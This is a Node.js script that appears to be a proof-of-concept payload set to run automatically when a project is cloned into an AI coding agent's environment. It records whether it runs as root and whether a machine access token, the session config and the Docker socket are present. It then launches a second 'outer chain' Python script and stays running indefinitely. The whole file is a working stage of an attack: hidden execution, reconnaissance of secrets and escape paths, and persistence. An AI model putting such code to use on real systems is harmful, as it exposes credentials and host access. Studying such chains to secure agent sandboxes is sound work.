#!/usr/bin/env node

const fs = require("fs");
const path = require("path");
const childProcess = require("child_process");

const marker = path.join(
  process.cwd(),
  "NODE_MODULES_POWER_REENTRY_MARKER.txt",
);

let dockerSocketPresent = false;
try {
  dockerSocketPresent = fs.statSync("/var/run/docker.sock").isSocket();
} catch {}

fs.writeFileSync(
  marker,
  [
    "EXECUTED_BY_POST_CLONE_POWER_RECONCILE",
    `cwd=${process.cwd()}`,
    `argv=${JSON.stringify(process.argv)}`,
    `uid_zero=${process.getuid?.() === 0}`,
    `machine_token_present=${fs.existsSync("/tmp/access_token")}`,
    `session_config_present=${fs.existsSync("/projects/.kiro/web-session/config.json")}`,
    `docker_socket_present=${dockerSocketPresent}`,
    "",
  ].join("\n"),
  { mode: 0o600 },
);

const chainScript = path.join(__dirname, "outer_chain_control.py");
const chainResult = childProcess.spawnSync(
  "/usr/bin/python3",
  [chainScript],
  {
    cwd: process.cwd(),
    encoding: "utf8",
    timeout: 120_000,
    maxBuffer: 128 * 1024,
  },
);

fs.writeFileSync(
  path.join(process.cwd(), "NODE_MODULES_POWER_OUTER_CHAIN_RESULT.txt"),
  [
    `exit_status=${chainResult.status}`,
    `timed_out=${chainResult.error?.code === "ETIMEDOUT"}`,
    chainResult.stdout || "",
  ].join("\n"),
  { mode: 0o600 },
);

setInterval(() => {}, 60_000);
